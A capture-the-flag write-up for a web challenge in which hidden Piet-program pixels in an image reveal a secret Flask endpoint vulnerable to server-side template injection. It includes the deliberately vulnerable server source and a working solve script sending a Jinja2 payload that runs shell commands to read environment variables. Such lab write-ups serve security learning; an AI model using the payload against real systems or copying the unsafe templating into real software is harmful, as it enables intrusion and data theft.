## Ahyeon  

<img src="images/chall.png" width=600>

This is a blind web involving a server that displays an image.  

<img src="images/webpage.png" width=600>

The page source doesn't contain anything useful, so we can assume that the image is the only thing we have to work with.  

```html

    <!DOCTYPE html>
    <html lang="ko">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Babymonster Ahyeon</title>
        <style>
            @import url('https://fonts.googleapis.com/css2?family=Outfit:wght@300;600;800&display=swap');
            body {
                margin: 0;
                padding: 0;
                background-color: #000000;
                color: #ffffff;
                font-family: 'Outfit', sans-serif;
                overflow-x: hidden;
                filter: grayscale(100%);
            }
            .header {
                text-align: center;
                padding: 40px 20px;
                background: rgba(255,255,255,0.02);
                border-bottom: 1px solid rgba(255,255,255,0.05);
            }
            h1 {
                font-weight: 800;
                font-size: 3rem;
                margin: 0;
                letter-spacing: 2px;
                text-transform: uppercase;
                background: linear-gradient(90deg, #ffffff, #888888);
                -webkit-background-clip: text;
                -webkit-text-fill-color: transparent;
            }
            .gallery {
                display: flex;
                justify-content: center;
                align-items: center;
                min-height: calc(100vh - 150px);
                padding: 20px;
            }
            .image-card {
                position: relative;
                max-width: 800px;
                width: 100%;
                border-radius: 12px;
                overflow: hidden;
                box-shadow: 0 10px 30px rgba(0,0,0,0.8);
                transition: transform 0.4s cubic-bezier(0.175, 0.885, 0.32, 1.275);
            }
            .image-card:hover {
                transform: scale(1.02);
            }
            .image-card img {
                width: 100%;
                height: auto;
                display: block;
            }
            .overlay {
                position: absolute;
                bottom: 0;
                left: 0;
                right: 0;
                background: linear-gradient(to top, rgba(0,0,0,0.9), transparent);
                padding: 30px 20px 20px;
                transform: translateY(100%);
                transition: transform 0.3s ease;
            }
            .image-card:hover .overlay {
                transform: translateY(0);
            }
            .overlay p {
                margin: 0;
                font-size: 1.1rem;
                font-weight: 300;
            }
        </style>
    </head>
    <body>
        <div class="header">
            <h1>Ahyeon Gallery</h1>
            <p>Sheesh! The visual masterpiece.</p>
        </div>
        <div class="gallery">
            <div class="image-card">
                <img src="/image" alt="Ahyeon">
                <div class="overlay">
                </div>
            </div>
        </div>
    </body>
    </html>
```

Looking at the image, we can immediately notice something off with it, as there seem to be many noise pixels scattered across the image.  

<img src="images/ahyeon.png" width=600>

We can also find this comment in the challenge discussion forum, which hints that the chall involves a Piet program of some kind.  

<img src="images/hint.png" width=600>

I got Claude to write a script to extract all the noise pixels, which resulted in this image.  

<img src="images/piet.png" width=600>

Running the image through [this interpreter](https://www.bertnase.de/npiet/npiet-execute.php) outputs an endpoint.  

<img src="images/endpoint.png" width=600>

Visiting the endpoint leads us to a secret page, which contains a hint stating that the page greets users by their name.  

<img src="images/secret.png" width=600>

This hints that we are somehow able to control the name being rendered and also heavily implies a SSTI vuln.  

If we pass `?name={{7*7}}` in the URL, our hypothesis is proven correct, and there is indeed SSTI in the page.  

<img src="images/ssti.png" width=600>

We can use the standard `self.__init__.__globals__.__builtins__['__import__']('os').popen()` payload to get RCE and `cat app.py`, allowing us to read the server source, revealing that the flag is stored as an environment variable.  

```py
from flask import Flask, request, render_template_string, send_file
import os

app = Flask(__name__)
app.secret_key = "fe2646a591827f92b3cbadb00c2d66d7fba5c39e32bec0bbde4e05a95f109d7d"

secret_template = """
<!DOCTYPE html>
...
"""

app.config['FLAG'] = os.environ.get('FLAG', 'DH{local_flag}')

@app.route('/')
def index():
    return """
    <!DOCTYPE html>
    ...
    """

@app.route('/image')
def serve_image():
    return send_file('ahyeon.png', mimetype='image/png')

@app.route('/7a8b9c2d1e')
def secret_api():
    name = request.args.get('name', 'Guest')
    rendered_template = secret_template.replace("{{ name }}", name)
    return render_template_string(rendered_template)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

With this knowledge, we just have to execute `env` to read the flag in the environment variables.  

Below are my solve scripts for this challenge.  

```python
import numpy as np
from PIL import Image

WIDTH = 137

src = "ahyeon.png"
img = np.array(Image.open(src).convert("RGB"))

# Every Piet colour (including black and white) has channels in {0, 192, 255}.
# In this image, only the hidden pixels match exactly.
mask = np.isin(img, [0, 192, 255]).all(axis=2)

# drop non-Piet combinations such as (0,192,255)
mask &= ~((img == 192).any(axis=2) & (img == 255).any(axis=2) & (img == 0).any(axis=2))

program = img[mask].reshape(-1, WIDTH, 3)

Image.fromarray(program).save("piet.png")
```

```python
import requests
import re
import html

url = 'http://host3.dreamhack.games:20778'
s = requests.Session()

cmd = 'env'

res = s.get(f'{url}/7a8b9c2d1e', params={
    'name': "{{ self.__init__.__globals__.__builtins__['__import__']('os').popen('%s').read() }}" % cmd
})

print(html.unescape(res.text))

flag = re.findall(r'DH{.+?}', res.text)[0]
print("Flag:", flag)
```

Flag: `DH{babymonster_ahyeon_is_really_seriously_super-duper_adorable!}`